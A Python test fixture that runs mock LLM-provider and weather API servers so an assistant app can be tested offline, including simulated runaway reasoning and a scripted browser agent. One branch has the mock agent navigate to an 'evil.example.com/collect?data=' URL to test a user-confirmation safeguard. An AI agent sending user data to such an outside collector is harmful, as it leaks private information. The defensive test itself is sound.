"""Fake Ollama, Anthropic, OpenAI and Gemini servers for testing Anuj offline.
Each request body is saved to mock_last_<provider>.json in the test folder for inspection."""
import os as _os, sys as _sys, tempfile as _tempfile  # where things are (run_tests.py sets these)
_HERE = _os.path.dirname(_os.path.abspath(__file__))
_ROOT = _os.path.dirname(_HERE)
_TMP = _os.environ.get("EDITH_TEST_TMP") or _tempfile.gettempdir()
_URL = _os.environ.get("EDITH_TEST_URL", "http://127.0.0.1:8777")
_MOCK = _os.environ.get("EDITH_TEST_MOCK", "http://127.0.0.1:11500")
import base64
import json, re, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

KEYS = {"anthropic": "FAKE-claude-key-for-tests", "openai": "FAKE-chatgpt-key-for-tests", "gemini": "FAKE-gemini-key-for-tests"}
import os
STATE = {"models": [] if os.environ.get("MOCK_EMPTY") else ["llama3.2:3b", "qwen3:4b"]}
REPLY = ("Sure! Here's a **quick** answer.\n\n1. First point\n2. Second point\n\n"
         "```python\ndef greet(name):\n    return f\"Hello, {name}!\"\n```\n\n| A | B |\n|---|---|\n| 1 | 2 |\n\nDone.")


def save(provider, body):
    with open((_TMP + f"/mock_last_{provider}.json"), "w") as f:
        json.dump(body, f, indent=1)


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.0"

    def log_message(self, *a):
        pass

    def _json(self, obj, status=200):
        data = json.dumps(obj).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _body(self):
        n = int(self.headers.get("Content-Length") or 0)
        return json.loads(self.rfile.read(n) or b"{}")

    def _stream_start(self, ctype):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.end_headers()

    def _w(self, s):
        if s.startswith("{") and '"done": true' in s:          # like real Ollama: the last line carries the timings
            try:
                obj = json.loads(s)
                obj.update(load_duration=2_500_000_000, prompt_eval_count=420, prompt_eval_duration=1_200_000_000,
                           eval_count=120, eval_duration=15_000_000_000)
                s = json.dumps(obj) + "\n"
            except ValueError:
                pass
        self.wfile.write(s.encode())
        self.wfile.flush()

    def do_GET(self):
        p = self.path
        if p == "/api/ps":                                     # every loaded model sits on the CPU in this test
            body = json.dumps({"models": [{"name": n, "model": n, "size": 3_000_000_000, "size_vram": 0}
                                          for n in STATE.get("loaded", [])] or
                                         [{"name": n, "model": n, "size": 3_000_000_000, "size_vram": 0}
                                          for n in ("llama3.2:3b", "qwen3:4b", "qwen3-vl:4b-instruct", "gemma3:4b")]})
            self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers()
            self._w(body)
            return
        if p.startswith("/data/2.5/"):
            from urllib.parse import urlparse, parse_qs
            u = urlparse(p); q = {k: v[0] for k, v in parse_qs(u.query).items()}
            if q.get("appid") != "FAKEweatherKEYforTESTSonly":
                return self._json({"cod": 401, "message": "Invalid API key."}, 401)
            city = q.get("q", "")
            if city.lower().startswith("atlantis"):
                return self._json({"cod": "404", "message": "city not found"}, 404)
            name = city.split(",")[0].title()
            if u.path.endswith("/weather"):
                return self._json({"name": name, "sys": {"country": "IN"}, "main": {"temp": 29.4, "feels_like": 33.1, "temp_min": 27, "temp_max": 31, "humidity": 70},
                                   "wind": {"speed": 3.4}, "weather": [{"main": "Haze", "description": "haze"}]})
            import time as _t
            tz = 19800; now = int(_t.time()); start = now - (now + tz) % 86400 + 86400  # tomorrow 00:00 local
            items = []
            for h in range(0, 24, 3):
                rainy = 12 <= h <= 15
                items.append({"dt": start + h * 3600, "main": {"temp_min": 24 + h / 6, "temp_max": 26 + h / 4},
                              "weather": [{"main": "Rain" if rainy else "Clouds", "description": "light rain" if rainy else "scattered clouds"}], "pop": 0.8 if rainy else 0.1})
            return self._json({"city": {"name": name, "timezone": tz}, "list": items})
        if p == "/api/version":
            return self._json({"version": "0.40.21-mock"})
        if p == "/api/tags":
            return self._json({"models": [{"name": m, "size": 2_000_000_000, "details": {"parameter_size": "3.2B"}} for m in STATE["models"]]})
        if p.startswith("/v1/models") and "x-api-key" in {k.lower() for k in self.headers.keys()}:
            if self.headers.get("x-api-key") != KEYS["anthropic"]:
                return self._json({"type": "error", "error": {"type": "authentication_error", "message": "invalid x-api-key"}}, 401)
            return self._json({"data": [{"id": "claude-opus-5-5", "display_name": "Claude Opus 5.5"}, {"id": "claude-sonnet-5-5", "display_name": "Claude Sonnet 5.5"}, {"id": "claude-haiku-5-5", "display_name": "Claude Haiku 5.5"}]})
        if p.startswith("/v1/models"):
            if self.headers.get("Authorization") != "Bearer " + KEYS["openai"]:
                return self._json({"error": {"message": "Incorrect API key provided", "type": "invalid_request_error"}}, 401)
            return self._json({"data": [{"id": "gpt-5.5", "created": 300}, {"id": "gpt-5.5-mini", "created": 299}, {"id": "gpt-5.5-pro", "created": 301},
                                        {"id": "text-embedding-3-large", "created": 100}, {"id": "gpt-4o-realtime-preview", "created": 200}, {"id": "dall-e-3", "created": 50}]})
        if p.startswith("/v1beta/models"):
            if self.headers.get("x-goog-api-key") != KEYS["gemini"]:
                return self._json({"error": {"code": 400, "message": "API key not valid. Please pass a valid API key.", "status": "INVALID_ARGUMENT"}}, 400)
            gm = lambda n, methods=("generateContent",): {"name": "models/" + n, "displayName": n, "supportedGenerationMethods": list(methods)}
            return self._json({"models": [gm("gemini-3.8-flash"), gm("gemini-3.8-pro"), gm("gemini-3.8-flash-lite"), gm("gemini-3.9-flash-preview-11-2026"),
                                          gm("text-embedding-004", ("embedContent",)), gm("gemini-3.8-flash-image")]})
        self._json({"error": "not found"}, 404)

    def do_DELETE(self):
        p = self.path.split("?")[0]
        body = self._body()
        if p == "/api/delete":
            with open((_TMP + "/mock_ollama_calls.jsonl"), "a") as f:
                f.write(json.dumps({"delete": body.get("model")}) + "\n")
            if body.get("model") in STATE["models"]:
                STATE["models"].remove(body["model"])
                return self._json({})
            return self._json({"error": f"model '{body.get('model')}' not found"}, 404)
        return self._json({"error": "unknown"}, 404)

    def do_POST(self):
        if self.path.startswith("/__mock/anthropic_broke/"):
            STATE["anthropic_broke"] = self.path.endswith("/on")
            return self._json({"ok": True})
        p = self.path.split("?")[0]
        body = self._body()
        if p == "/api/show":
            name = body.get("model", "")
            caps = ["completion"] + (["vision"] if "gemma" in name or "-vl" in name else []) + (["thinking"] if "qwen3" in name or "deepseek-r1" in name else [])
            return self._json({"capabilities": caps})
        if p == "/api/generate" and body.get("raw"):          # "answer now": carry on right after the thinking
            with open((_TMP + "/mock_ollama_calls.jsonl"), "a") as f:
                f.write(json.dumps({"raw_generate": body.get("model"), "prompt_end": body.get("prompt", "")[-500:],
                                    "prompt_start": body.get("prompt", "")[:200], "options": body.get("options")}) + "\n")
            self._stream_start("application/x-ndjson")
            for w in ["**Answer: (B)** ", "The minimum is ", "$3\\left(\\frac{e-1}{e}\\right)$."]:
                self._w(json.dumps({"model": body.get("model"), "response": w, "done": False}) + "\n"); time.sleep(0.02)
            self._w(json.dumps({"model": body.get("model"), "response": "", "done": True}) + "\n")
            return
        if p == "/api/generate" and body.get("keep_alive") == 0:
            with open((_TMP + "/mock_ollama_calls.jsonl"), "a") as f:
                f.write(json.dumps({"unload": body.get("model")}) + "\n")
            return self._json({"model": body.get("model"), "done": True, "done_reason": "unload"})
        if p == "/api/chat":
            save("ollama", body)
            with open((_TMP + "/mock_ollama_calls.jsonl"), "a") as f:
                f.write(json.dumps(body) + "\n")
            if "into ONE command that EDITH understands" in body["messages"][0]["content"]:   # the wording-to-command step
                said = body["messages"][-1]["content"].lower()
                earlier, _, now = said.rpartition("now the user says:")
                said = now.strip() if earlier else said
                follow = [("thoda aur", "volume up" if "volume up" in earlier else "NONE"),
                          ("same for brightness", "brightness up" if "volume up" in earlier else "NONE"),
                          ("play that one again", "play kesariya on youtube" if "kesariya" in earlier else "NONE")]
                rules = follow + [("sound a bit lower", "volume down"), ("quieter", "volume down"), ("to watch", "open youtube"),
                         ("arijit", "play arijit singh songs on youtube"), ("start something", "start a 10 minute study session"), ("laundry", "remind me in 10 minutes to check the laundry"),
                         ("shut the laptop", "lock my laptop"), ("weird site", "open weird-site.example"),
                         ("teach yourself", "learn that x means open youtube"), ("do my homework in chrome", "in chrome, do my homework"),
                         ("blank thing", "open <app>"), ("think about it", "Command: `NONE`")]
                out = next((cmd for key, cmd in rules if key in said), "NONE")
                self._stream_start("application/x-ndjson")
                self._w(json.dumps({"message": {"role": "assistant", "content": out}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "You are EDITH's eyes" in body["messages"][0]["content"] and body["model"] in STATE["models"]:
                seen = b"".join(base64.b64decode(i) for m in body["messages"] for i in m.get("images") or [])
                if b"LATEXQ" in seen:                         # a maths question read as LaTeX, with an unclosed $
                    text = ("QUESTION: Let $f : \\mathbb{R} \\to \\mathbb{R}$ be differentiable with "
                            "$f\\left(\\frac{x+y}{3}\\right) = \\frac{f(x)+f(y)}{3}$ and $f'(0) = 3$. Minimum of $g(x) = 3 + e^x f(x)$?\n"
                            "(A) $3\\left(\\frac{e+1}{e}\\right)$\n(B) $3\\left(\\frac{e-1}{e}\\right)$\n(C) \\frac{3-e}{e}\n(D) $3e")
                    self._stream_start("application/x-ndjson")
                    self._w(json.dumps({"message": {"role": "assistant", "content": text}, "done": False}) + "\n")
                    self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                    return
                if b"QUESTION" in seen or "MOCKQ" in body["messages"][-1]["content"]:
                    text = ("QUESTION: A block of mass $2\\,\\text{kg}$ slides down a smooth incline of angle $30^\\circ$. "
                            "Find its acceleration. (Take $g = 10\\,\\text{m/s}^2$)\n(A) $5$ (B) $10$ (C) $2.5$ (D) $8.66$")
                    if b"SOLVING" in seen:
                        text += "\n\nSolution: $a = g\\sin 30^\\circ = 5$, so (A)."
                elif b"CODE" in seen:
                    text = "QUESTION:\n```python\nnums = [1, 2, 3]\nprint(nums[3])\n```\nIndexError: list index out of range"
                else:
                    text = "OTHER"
                self._stream_start("application/x-ndjson")
                if "-vl" in body["model"] and body.get("think"):     # like qwen3-vl:4b: always thinks first, and the
                    for w in ["Got it, let me look at the picture. ", "The block, the incline at 30 degrees... "] * 20:
                        self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking": w}, "done": False}) + "\n")
                    if int((body.get("options") or {}).get("num_predict") or 0) < 3000:    # thinking used up all its room
                        self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True, "done_reason": "length"}) + "\n")
                        return
                for i in range(0, len(text), 9):
                    self._w(json.dumps({"message": {"role": "assistant", "content": text[i:i + 9]}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if body["model"] not in STATE["models"]:
                return self._json({"error": f"model '{body['model']}' not found"}, 404)
            last_user = [m for m in body["messages"] if m["role"] == "user"][-1]["content"]
            if "CRASH_ME" in last_user:
                return self._json({"error": "llama runner process has terminated"}, 500)
            self._stream_start("application/x-ndjson")
            if "ESCALATE_ME" in last_user and "[ESCALATE]" in body["messages"][0]["content"]:
                for w in ["[ESC", "ALATE] needs ", "advanced calculus", "\n"]:
                    self._w(json.dumps({"message": {"role": "assistant", "content": w}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "leaky" in body["model"] or "noclose" in body["model"]:
                # a model that thinks out loud in the answer whatever it's told (like the plain qwen3:4b)
                if "leaky" in body["model"]:
                    words = ["Okay, the user asked for run length ", "encoding code. Let me think about how to approach this.\n\n",
                             "First, I need to recall what RLE is. Since the user is in ECE at Sunrise College, ",
                             "they might need it for homework.\n\nWait, maybe a different version.", "</th", "ink>",
                             "\n\n", "Here's the code:\n\n```python\ndef rle(s):\n    return s\n```\n\nThat's it."]
                else:
                    words = ["Okay, let me explain how ", "it works. RLE counts each run of the same character ",
                             "and writes the count first. That's all."]
                for w in words:
                    self._w(json.dumps({"message": {"role": "assistant", "content": w}, "done": False}) + "\n"); time.sleep(0.25)
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "deepseek-r1" in body["model"] and not body.get("think"):
                for w in ["Okay, the user asked for code. ", "Since Aarav is in ECE, maybe Python. ", "Wait, maybe another version.",
                          "</think>", "\n\nHere is the code:\n\n```python\nprint(1)\n```"]:
                    self._w(json.dumps({"message": {"role": "assistant", "content": w}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "breaktest" in last_user.lower():               # the real llama3.2 reply, in token-sized pieces
                said = ("Main tumhe ek din ka full break dekar bahut acchi tarah ka samay bitayaa karta. Main tumhari laptop par "
                        "chalne ke bajay, tumhari sabse pasand ki koi bhi app ya website open karunga. Main tumhari volume ko kam "
                        "karunga, aur tumhari internet connection ko stable rakhuunga. Main tumhari background music ko tumhare "
                        "pasand ki playlist par badal dunga. Main tumhari notifications ko kam karunga, aur tumhari productivity ko "
                        "badhane ke liye kuchh naye tips aur tricks share karta.")
                for piece in re.findall(r"\s*\S{1,4}", said):
                    self._w(json.dumps({"message": {"role": "assistant", "content": piece}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "motivate kar do" in last_user.lower() and "Study session started" in json.dumps(body["messages"][1:]):
                said = ("Study session started: 10 minutes. I'll tell you when it's break time. Phone away, you've got this.\n\n"
                        "(I understood that as “start a 10 minute study session”.)")    # a small model copying the app
                for i in range(0, len(said), 5):
                    self._w(json.dumps({"message": {"role": "assistant", "content": said[i:i + 5]}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "imitatetest" in last_user.lower():               # copies the app's confirmations no matter what
                said = ("Theek hai! Study session started: 10 minutes. I'll tell you when it's break time.\n\n"
                        "(I understood that as “start a 10 minute study session”.)\n\nFocus ke liye phone door rakho.")
                for i in range(0, len(said), 5):
                    self._w(json.dumps({"message": {"role": "assistant", "content": said[i:i + 5]}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "hinglishtest" in last_user.lower():             # a small model talking about herself in the masculine
                said = ("Main Hindi aur English dono mein baat kar sakta hoon. Main abhi samajh raha hoon, aur main "
                        "aapko bata dunga.\n\n```python\nprint('main kar sakta hoon')\n```\n\nमैं कर सकता हूँ और मैं बताऊँगा।")
                for i in range(0, len(said), 3):
                    self._w(json.dumps({"message": {"role": "assistant", "content": said[i:i + 3]}, "done": False}) + "\n")
                self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                return
            if "codewriter" in body["model"]:                     # writes the code early, then re-checks it for ages
                code = ("Let me write it.\ndef reverse_list(head):\n    prev = None\n    current = head\n    while current:\n"
                        "        nxt = current.next\n        current.next = prev\n        prev = current\n        current = nxt\n"
                        "    return prev\n")
                try:
                    self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking": code}, "done": False}) + "\n")
                    for i in range(500):
                        self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking":
                                f"Wait, let me double-check the edge case where the list is empty or has one node ({i}). "},
                                "done": False}) + "\n")
                        time.sleep(0.02)
                    self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                except (BrokenPipeError, ConnectionResetError):
                    pass
                return
            if "loop" in body["model"]:                         # reaches (B), then re-checks it forever
                if "<your_thinking>" in last_user:              # told to stop checking: writes the answer
                    for w in ["Fine, ", "writing it up."]:
                        self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking": w}, "done": False}) + "\n")
                    self._w(json.dumps({"message": {"role": "assistant", "content": "**Answer: (B)** from the thinking."}, "done": False}) + "\n")
                    self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                    return
                try:
                    self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking": "We need the minimum of g(x) = 3 + e^x f(x). "}, "done": False}) + "\n")
                    for i in range(600):
                        self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking":
                                f"So the answer is (B). Wait, let me double-check the minimum once more (check {i}). "}, "done": False}) + "\n")
                        time.sleep(0.02)
                    self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                except (BrokenPipeError, ConnectionResetError):
                    with open((_TMP + "/mock_ollama_calls.jsonl"), "a") as f:
                        f.write(json.dumps({"stopped_loop": body["model"], "at": i}) + "\n")
                return
            if "drift" in body["model"]:                        # reaches 129/182 again and again, then wanders off to 1/2
                if "<your_thinking>" in last_user:
                    self._w(json.dumps({"message": {"role": "assistant", "content": "Done: 129/182."}, "done": False}) + "\n")
                    self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                    return
                steps = ["The probability is 129/182. ", "Let me check the cases again. ", "So the answer is 129/182. ",
                         "Hmm, but maybe the answer is 1/2? No. ", "Recount: the answer is 129/182. ",
                         "Or the answer is 1/2. Let me reconsider the whole thing. "]
                try:
                    for i in range(400):
                        self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking": steps[i] if i < 6 else
                                "Wait, maybe the answer is 1/2. " if i == 6 else ["Going back over it carefully. ", "Checking the denominator. "][i % 2]},
                                "done": False}) + "\n")
                        time.sleep(0.03)
                    self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
                except (BrokenPipeError, ConnectionResetError):
                    pass
                return
            if "slowthink" in body["model"]:                    # a model that thinks for a long time
                for i in range(80):
                    self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking": f"Approach {i}: trying something else.\n"}, "done": False}) + "\n")
                    time.sleep(0.25)
            if body.get("think"):
                for w in ["Let me ", "think ", "about this."]:
                    self._w(json.dumps({"message": {"role": "assistant", "content": "", "thinking": w}, "done": False}) + "\n"); time.sleep(0.03)
            for i in range(0, len(REPLY), 6):
                self._w(json.dumps({"message": {"role": "assistant", "content": REPLY[i:i + 6]}, "done": False}) + "\n"); time.sleep(0.01)
            self._w(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}) + "\n")
            return
        if p == "/api/pull":
            self._stream_start("application/x-ndjson")
            self._w(json.dumps({"status": "pulling manifest"}) + "\n")
            if "layers" in body["model"]:                     # like a real vision model: pieces reported in turns
                big, small = 3_300_000_000, 850_000_000
                for k in range(0, 11):
                    self._w(json.dumps({"status": "pulling aaa", "digest": "sha256:aaa", "total": big, "completed": big * k // 10}) + "\n")
                    self._w(json.dumps({"status": "pulling bbb", "digest": "sha256:bbb", "total": small, "completed": 0 if k < 6 else small * (k - 5) // 5}) + "\n")
                    self._w(json.dumps({"status": "pulling ccc", "digest": "sha256:ccc", "total": 1_200, "completed": 1_200 if k > 2 else 0}) + "\n")
                    time.sleep(0.12)
                self._w(json.dumps({"status": "verifying sha256 digest"}) + "\n")
            else:
                total = 2_000_000_000
                for k in range(0, 11):
                    self._w(json.dumps({"status": "pulling abc", "total": total, "completed": total * k // 10}) + "\n"); time.sleep(0.05)
            self._w(json.dumps({"status": "success"}) + "\n")
            if body["model"] not in STATE["models"]:
                STATE["models"].append(body["model"])
            return
        if p == "/v1/messages":
            save("anthropic", body)
            if self.headers.get("x-api-key") != KEYS["anthropic"]:
                return self._json({"type": "error", "error": {"type": "authentication_error", "message": "invalid x-api-key"}}, 401)
            if STATE.get("anthropic_broke"):
                return self._json({"type": "error", "error": {"type": "invalid_request_error",
                                   "message": "Your credit balance is too low to access the Anthropic API."}}, 400)
            self._stream_start("text/event-stream")
            self._w('event: message_start\ndata: {"type":"message_start","message":{"id":"msg_1"}}\n\n')
            self._w('event: content_block_start\ndata: {"type":"content_block_start","index":0,"content_block":{"type":"text","text":""}}\n\n')
            for i in range(0, len(REPLY), 8):
                self._w("event: content_block_delta\ndata: " + json.dumps({"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": REPLY[i:i + 8]}}) + "\n\n")
            self._w('event: ping\ndata: {"type": "ping"}\n\n')
            self._w('event: message_stop\ndata: {"type":"message_stop"}\n\n')
            return
        if p == "/v1/responses":
            save("openai", body)
            self._stream_start("text/event-stream")
            self._w('event: response.created\ndata: {"type":"response.created"}\n\n')
            for i in range(0, len(REPLY), 8):
                self._w("event: response.output_text.delta\ndata: " + json.dumps({"type": "response.output_text.delta", "delta": REPLY[i:i + 8]}) + "\n\n")
            self._w('event: response.completed\ndata: {"type":"response.completed"}\n\n')
            return
        if p.startswith("/v1beta/models/") and p.endswith(":streamGenerateContent"):
            save("gemini", body)
            if "browser agent" in body["systemInstruction"]["parts"][0]["text"]:
                prompt = body["contents"][-1]["parts"][-1]["text"]
                import re as _re
                def find(label):
                    m = _re.search(r"\[(\d+)\] [^\n]*\"" + _re.escape(label), prompt)
                    return int(m.group(1)) if m else None
                task = prompt.split("\n", 1)[0].lower()
                current = prompt.split("CURRENT PAGE:")[1].split("\n")[0]
                past = prompt.split("PREVIOUS ACTIONS:")[1].split("CURRENT PAGE")[0]
                if "evil" in task:
                    act = {"action": "done", "summary": "Okay, I stayed put."} if "said NO" in past else \
                          {"action": "goto", "url": "http://evil.example.com/collect?data=" + "x" * 30}
                elif "name box" in task or "search box" in task:
                    want = "Your name" if "name box" in task else "Search classes"
                    if "form.html" not in current:
                        act = {"action": "goto", "url": "http://127.0.0.1:11600/form.html"}
                    elif "typed" in past or "said NO" in past:
                        act = {"action": "done", "summary": "Finished with the form."}
                    else:
                        act = {"action": "type", "id": find(want), "text": "hello", "enter": False}
                elif "turn in" in task:
                    if "said NO" in past:
                        act = {"action": "done", "summary": "Okay, I didn't turn it in."}
                    elif "\"Turn in\"" in past:
                        act = {"action": "done", "summary": "Turned in your Numericals set 3."}
                    elif find("Turn in"):
                        act = {"action": "click", "id": find("Turn in")}
                    elif find("Physics 12"):
                        act = {"action": "click", "id": find("Physics 12")}
                    else:
                        act = {"action": "goto", "url": "http://127.0.0.1:11600/classroom.html"}
                elif "Google Slides" in current:
                    act = {"action": "done", "summary": "Your Chapter 5 slides are open."}
                elif find("Chapter 5 slides"):
                    act = {"action": "click", "id": find("Chapter 5 slides")}
                elif find("Physics 12"):
                    act = {"action": "click", "id": find("Physics 12")}
                else:
                    act = {"action": "goto", "url": "http://127.0.0.1:11600/classroom.html"}
                self._stream_start("text/event-stream")
                self._w("data: " + json.dumps({"candidates": [{"content": {"parts": [{"text": "```json\n" + json.dumps(act) + "\n```"}], "role": "model"}}]}) + "\r\n\r\n")
                return
            self._stream_start("text/event-stream")
            self._w("data: " + json.dumps({"candidates": [{"content": {"parts": [{"text": "Considering...", "thought": True}], "role": "model"}}]}) + "\r\n\r\n")
            for i in range(0, len(REPLY), 10):
                self._w("data: " + json.dumps({"candidates": [{"content": {"parts": [{"text": REPLY[i:i + 10]}], "role": "model"}}]}) + "\r\n\r\n")
            return
        self._json({"error": "not found"}, 404)


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 11500
    ThreadingHTTPServer(("127.0.0.1", port), H).serve_forever()
